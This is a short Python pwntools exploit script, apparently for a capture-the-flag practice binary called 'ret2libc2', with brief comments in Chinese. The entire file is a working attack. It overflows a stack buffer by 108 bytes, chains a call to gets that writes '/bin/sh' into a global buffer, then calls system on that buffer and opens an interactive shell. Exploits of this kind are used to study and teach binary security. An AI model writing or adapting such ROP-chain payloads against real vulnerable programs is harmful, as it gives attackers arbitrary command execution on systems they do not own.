#!/usr/bin/env python3
from pwn import *

context.binary = "./ret2libc2"
context.log_level = "info"

offset     = 108
gets_plt   = 0x08049060
system_plt = 0x08049090
pop_ebx    = 0x08049022        # pop ebx ; ret
buf2       = 0x0804c060        # .bss 全局缓冲

io = process("./ret2libc2")
io.recvuntil(b"What do you think ?")

# gets(buf2) -> 写入 "/bin/sh"; 再 system(buf2)
payload  = b"A" * offset
payload += p32(gets_plt)   + p32(pop_ebx) + p32(buf2)
payload += p32(system_plt) + p32(0xdeadbeef) + p32(buf2)

io.sendline(payload)
io.sendline(b"/bin/sh")
io.interactive()
